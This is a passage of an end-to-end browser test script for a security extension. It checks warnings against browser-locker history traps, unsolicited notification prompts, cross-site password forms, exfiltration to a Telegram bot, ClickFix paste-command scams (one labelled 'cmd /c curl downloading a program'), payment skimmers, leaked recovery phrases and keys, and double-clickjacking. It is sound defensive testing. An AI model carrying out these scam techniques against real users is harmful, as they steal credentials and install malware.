  for (const via of Object.values(DIALOG_CLOSE)) {
    pg = await closeDialog(DIALOG_ENTRIES, via);
    ok(`browser-locker: a page closing its own dialog (${via}.back) stays on the page`, new URL(pg.url()).host.startsWith(HOST_A), pg.url());
    await pg.goBack().catch(() => {});
    await pg.waitForURL((u) => u.host.startsWith(HOST_PREV), { timeout: NAV_TIMEOUT_MS }).catch(() => {});
    ok(`browser-locker: after that (${via}.back), one Back press goes to the previous website`, new URL(pg.url()).host.startsWith(HOST_PREV), pg.url());
    await pg.close();
  }
  pg = await closeDialog(PUSHED_ENTRIES, DIALOG_CLOSE.HISTORY);   // a trap that removes one entry itself is still a trap
  ok("browser-locker: a trap page stepping back once itself stays on the page", new URL(pg.url()).host.startsWith(HOST_A), pg.url());
  await pg.goBack().catch(() => {});
  await pg.waitForURL((u) => u.host.startsWith(HOST_PREV), { timeout: NAV_TIMEOUT_MS }).catch(() => {});
  ok("browser-locker: …and the user's next Back press still skips the remaining entries", new URL(pg.url()).host.startsWith(HOST_PREV), pg.url());
  await pg.close();

  // ── Notification prompts without a click ──
  pg = await open(HOST_A, "/notify");
  await pg.waitForFunction(() => window.__onLoad, null, { timeout: NAV_TIMEOUT_MS }).catch(() => {});
  const noClick = await pg.evaluate(() => window.__onLoad);
  ok("notifications: a prompt without a click is answered \"default\" by 3P Matrix",
     noClick === "default" && pg.logs.some((t) => t.includes(LOG_MARK) && /notification prompt/.test(t)), { noClick, logs: pg.logs });
  const before = pg.logs.length;
  await pg.click("#b"); await sleep(APPLY_SETTLE_MS);
  ok("notifications: after a click the request is passed to Chrome", !pg.logs.slice(before).some((t) => /notification prompt/.test(t)), pg.logs.slice(before));
  await pg.close();

  // ── Password-form warning ──
  pg = await open(HOST_A, "/form-other");
  await pg.fill("#pw", PASSWORD);
  await pg.click("#go");
  await sleep(HOLD_CHECK_MS);
  ok("password form: to another site → held (not sent)", new URL(pg.url()).host.startsWith(HOST_A), pg.url());
  await pg.keyboard.press("Escape"); await sleep(HOLD_CHECK_MS);
  ok("password form: Esc closes the warning, nothing sent", new URL(pg.url()).host.startsWith(HOST_A), pg.url());
  await pg.click("#go"); await sleep(HOLD_CHECK_MS);
  await pg.keyboard.press("Tab"); await pg.keyboard.press("Enter");      // focus starts on Go back; Tab → Continue
  await pg.waitForURL((u) => u.host.startsWith(HOST_B), { timeout: NAV_TIMEOUT_MS }).catch(() => {});
  ok("password form: Continue sends it", new URL(pg.url()).host.startsWith(HOST_B), pg.url());
  await pg.close();
  pg = await open(HOST_A, "/form-same");
  await pg.fill("#pw", PASSWORD); await pg.click("#go");
  await pg.waitForURL((u) => u.pathname === "/done", { timeout: NAV_TIMEOUT_MS }).catch(() => {});
  ok("password form: same site → sent at once", new URL(pg.url()).pathname === "/done", pg.url());
  await pg.close();
  pg = await open(HOST_A, "/form-spa");
  const errors = [];
  pg.on("console", (m) => { if (/not connected/i.test(m.text())) errors.push(m.text()); });
  await pg.fill("#pw", PASSWORD); await pg.click("#go");
  await sleep(HOLD_CHECK_MS);
  ok("5.1.5: a single-page app's own sign-in handler runs and removes its form — no 'form is not connected' error",
     (await pg.textContent("#state")) === "signed-in" && errors.length === 0, { state: await pg.textContent("#state"), errors });
  await pg.close();
  pg = await open(HOST_A, "/form-nopw");
  await pg.fill("#q", "x"); await pg.click("#go");
  await pg.waitForURL((u) => u.host.startsWith(HOST_B), { timeout: NAV_TIMEOUT_MS }).catch(() => {});
  ok("password form: a form without a password field is never touched", new URL(pg.url()).host.startsWith(HOST_B), pg.url());
  await pg.close();
  pg = await open(HOST_A, "/form-programmatic");
  await pg.click("#go"); await sleep(HOLD_CHECK_MS);
  ok("password form: form.submit() by a script is caught too", new URL(pg.url()).host.startsWith(HOST_A), pg.url());
  await pg.close();
  // Next version: a fake password field (text field shown as dots by CSS) counts as a password field.
  pg = await open(HOST_A, "/form-masked");
  await pg.fill("#pw", PASSWORD); await pg.click("#go"); await sleep(HOLD_CHECK_MS);
  ok("next version: a form with a FAKE password field to another site → held", new URL(pg.url()).host.startsWith(HOST_A), pg.url());
  await pg.close();
  pg = await open(HOST_A, "/form-masked-programmatic");
  await pg.click("#go"); await sleep(HOLD_CHECK_MS);
  ok("next version: …also when a script calls form.submit()", new URL(pg.url()).host.startsWith(HOST_A), pg.url());
  await pg.close();

  // ── Exfiltration to a messaging bot ──
  const [telegram] = X.EXFIL_CHANNELS.filter((c) => c.group === X.EXFIL_GROUP.MESSAGING_BOTS);
  pg = await open(HOST_PREV, "/plain");
  await pg.goto(url(HOST_A, "/exfil"));
  await pg.goto(url(HOST_A, "/exfil?step=2"));                              // a two-step kit: same site twice
  await pg.click("#go");
  await pg.waitForURL((u) => u.protocol === "chrome-extension:", { timeout: NAV_TIMEOUT_MS }).catch(() => {});
  const w = new URL(pg.url());
  ok("exfiltration: the tab shows the warning for the channel",
     w.pathname.endsWith(C.WARNING_PAGE.split("/").pop()) && w.searchParams.get(C.WARNING_REASON_PARAM) === telegram.id, pg.url());
  const signal = await pg.locator("#warnSignals li").first().textContent().catch(() => "");
  ok("exfiltration: the warning names the channel", signal.includes(telegram.label), signal);
  await pg.click("#btnBack");
  await pg.waitForURL((u) => u.host.startsWith(HOST_PREV), { timeout: NAV_TIMEOUT_MS * 2 }).catch(() => {});
  ok("exfiltration: Go back skips the phishing site's own pages", new URL(pg.url()).host.startsWith(HOST_PREV), pg.url());
  await pg.close();

  // ── Page-scam warnings: ClickFix and payment skimmer (5.0.7, C47) ──
  // Each twice: an ordinary scam page, and one that stops the scriptlet's event in the window capture phase.
  const PS = await import(pathToFileURL(join(EXT, "data/page-scam-reasons.js")).href);
  async function scamWarning(path, click) {
    const p = await open(HOST_A, path);
    if (click) await p.click("#go").catch(() => {});
    await p.waitForURL((u) => u.protocol === "chrome-extension:", { timeout: NAV_TIMEOUT_MS }).catch(() => {});
    const u = new URL(p.url());
    await p.close();
    return u.pathname.endsWith(C.WARNING_PAGE.split("/").pop()) ? u.searchParams.get(C.WARNING_REASON_PARAM) : null;
  }
  for (const [what, path, kind, click] of [
    ["ClickFix", "/clickfix", PS.PAGE_SCAM_KIND.CLICK_FIX, true],
    ["ClickFix, page stops the event", "/clickfix-hostile", PS.PAGE_SCAM_KIND.CLICK_FIX, true],
    ["ClickFix, cmd /c curl downloading a program (6.1.1)", "/clickfix-cmdcurl", PS.PAGE_SCAM_KIND.CLICK_FIX, true],
    ["ClickFix lure page, nothing copied (6.1.1)", "/clickfix-lure", PS.PAGE_SCAM_KIND.CLICK_FIX_LURE, true],
    ["help page naming Win+R and Ctrl+V, no fake check: no warning (6.1.1)", "/clickfix-help", null, true],
    ["ClickFix via the page's own copy listener (setData)", "/clickfix-setdata", PS.PAGE_SCAM_KIND.CLICK_FIX, true],
    ["ClickFix via a selected textarea and execCommand('copy')", "/clickfix-textarea", PS.PAGE_SCAM_KIND.CLICK_FIX, true],
    ["ClickFix via a blank same-site frame", "/clickfix-blankframe", PS.PAGE_SCAM_KIND.CLICK_FIX, true],
    ["ClickFix via a blank same-site frame made earlier (reached as window[0])", "/clickfix-blankframe-later", PS.PAGE_SCAM_KIND.CLICK_FIX, true],
    ["payment skimmer", "/checkout", PS.PAGE_SCAM_KIND.PAYMENT_SKIMMER, false],
    ["payment skimmer, page stops the event", "/checkout-hostile", PS.PAGE_SCAM_KIND.PAYMENT_SKIMMER, false],
    ["a wallet recovery phrase pasted (next version)", "/wallet-paste", PS.PAGE_SCAM_KIND.RECOVERY_PHRASE, true],
    ["a wallet recovery phrase typed into 12 boxes (next version)", "/wallet-boxes", PS.PAGE_SCAM_KIND.RECOVERY_PHRASE, true],
    ["a card number pasted into a message box (next version)", "/paste-card", PS.PAGE_SCAM_KIND.PASTE_CARD, true],
    ["a private key pasted into an editable box (next version)", "/paste-key", PS.PAGE_SCAM_KIND.PASTE_SECRET, true]
  ]) {
    const reason = await scamWarning(path, click);
    ok(`page scam: ${what} → red warning`, reason === kind, reason);
  }
  ok("next version: an ordinary 12-word sentence pasted → no warning", (await scamWarning("/wallet-sentence", true)) === null);

  // ── Next version — blockDoubleClickjacking ──
  // The page is brought to the front by closing the tab in front of it (as the scam closes its own window between
  // the two clicks); the press is sent straight through DevTools with no mouse move before it.
  async function press(p, at) {
    const cdp = await p.context().newCDPSession(p);
    try {
      for (const type of ["mousePressed", "mouseReleased"])
        await cdp.send("Input.dispatchMouseEvent", { type, x: at.x, y: at.y, button: "left", buttons: type === "mousePressed" ? 1 : 0, clickCount: 1 });
    } finally { await cdp.detach().catch(() => {}); }
  }
  async function moveTo(p, at) {
    const cdp = await p.context().newCDPSession(p);
    try {
      for (const x of [at.x + MOVE_AWAY_PX, at.x]) await cdp.send("Input.dispatchMouseEvent", { type: "mouseMoved", x, y: at.y });
    } finally { await cdp.detach().catch(() => {}); }
  }
  async function revealed() {
    const p = await open(HOST_A, "/allow");
    const cdp = await p.context().newCDPSession(p);
    await cdp.send("Emulation.setFocusEmulationEnabled", { enabled: false });   // real window focus events
    await cdp.detach().catch(() => {});
    const front = await ctx.newPage(); await sleep(SETTLE_MS);
    await front.close();                              // the page behind comes to the front now
    return p;
  }
  const clicks = (p) => p.evaluate(() => window.__clicks || 0);
  pg = await revealed();
  await press(pg, ALLOW_AT); await sleep(SETTLE_MS);
  ok("next version: a click on a page that just came to the front, mouse never moved → ignored", (await clicks(pg)) === 0, await clicks(pg));
  ok("next version: …and the \"Click ignored\" notice shows", await noticeShown(pg, CLICK_NOTICE_TITLE));
  await moveTo(pg, ALLOW_AT); await press(pg, ALLOW_AT); await sleep(SETTLE_MS);
  ok("next version: …after a real mouse move the next click works", (await clicks(pg)) === 1, await clicks(pg));
  await pg.close();
  pg = await revealed(); await sleep(APPEAR_GUARD_MS + SETTLE_MS);
  await press(pg, ALLOW_AT); await sleep(SETTLE_MS);
  ok("next version: the same click a moment later (after the guard time) works", (await clicks(pg)) === 1, await clicks(pg));
  await pg.close();
  pg = await open(HOST_A, "/allow");                  // just loaded (as page after page of "Next"), not brought to the front
  await press(pg, ALLOW_AT); await sleep(SETTLE_MS);
  ok("next version: a click right after a page load (no move) works — a load is not a sign", (await clicks(pg)) === 1, await clicks(pg));
  await pg.close();

  await send({ type: M.MSG_RESET_SETTINGS });
} catch (e) {
  didNotRun(e && e.message || String(e));
} finally {
  if (ctx) await ctx.close().catch(() => {});
  server.close();
}

console.log(failed ? `e2e-page-protections: ${failed} FAILED` : "e2e-page-protections: ALL PASS");
process.exit(failed ? EXIT.FAILED : EXIT.OK);
